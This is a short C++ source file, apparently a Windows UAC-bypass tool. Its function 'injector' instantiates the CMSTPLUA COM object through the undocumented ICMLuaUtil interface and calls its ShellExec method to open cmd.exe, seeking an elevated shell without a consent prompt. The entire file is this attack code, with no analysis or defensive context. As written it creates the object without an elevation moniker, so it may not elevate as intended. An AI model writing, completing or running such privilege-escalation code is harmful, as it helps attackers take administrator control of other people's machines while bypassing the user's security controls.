#include <Windows.h>
#include <atlbase.h>
#include <shlobj.h>
#include <shellapi.h>
#include <iostream>

#pragma comment(lib, "shell32.lib")

const wchar_t* CLSID_CMSTPLUA = L"{3E5FC7F9-9A51-4367-9063-A120244FBEC7}";
const wchar_t* IID_ICMLuaUtil = L"{6EDD6D74-C007-4E75-B76A-E5740995E24C}";

struct ICMLuaUtil : public IUnknown {
    virtual HRESULT STDMETHODCALLTYPE Method1() = 0;
    virtual HRESULT STDMETHODCALLTYPE Method2() = 0;
    virtual HRESULT STDMETHODCALLTYPE Method3() = 0;
    virtual HRESULT STDMETHODCALLTYPE Method4() = 0;
    virtual HRESULT STDMETHODCALLTYPE Method5() = 0;
    virtual HRESULT STDMETHODCALLTYPE Method6() = 0;
    virtual HRESULT STDMETHODCALLTYPE ShellExec(
        LPCWSTR lpFile,
        LPCWSTR lpParameters,
        LPCWSTR lpDirectory,
        ULONG fMask,
        ULONG nShow) = 0;
};

int injector() {
    HRESULT hr = CoInitialize(NULL);
    if (FAILED(hr)) {
        std::wcout << L"CoInitialize failed: " << std::hex << hr << std::endl;
        return -1;
    }

    CLSID clsid;
    IID iid;

    if (FAILED(CLSIDFromString(CLSID_CMSTPLUA, &clsid))) {
        std::wcout << L"CLSIDFromString failed\n";
        CoUninitialize();
        return -1;
    }
    if (FAILED(IIDFromString(IID_ICMLuaUtil, &iid))) {
        std::wcout << L"IIDFromString failed\n";
        CoUninitialize();
        return -1;
    }

    CComPtr<ICMLuaUtil> spLuaUtil;
    hr = CoCreateInstance(clsid, nullptr, CLSCTX_INPROC_SERVER, iid, (void**)&spLuaUtil);
    if (SUCCEEDED(hr) && spLuaUtil) {
        hr = spLuaUtil->ShellExec(
            L"C:\\Windows\\System32\\cmd.exe",
            nullptr,
            nullptr,
            SEE_MASK_DEFAULT,
            SW_SHOW);
        if (FAILED(hr)) {
            std::wcout << L"ShellExec failed: " << std::hex << hr << std::endl;
        }
    }
    else {
        std::wcout << L"CoCreateInstance failed: " << std::hex << hr << std::endl;
    }

    CoUninitialize();
    return 0;
}

int main() {
    injector();
    MessageBoxW(nullptr, L"Done", L"Info", MB_OK);
    return 0;
}
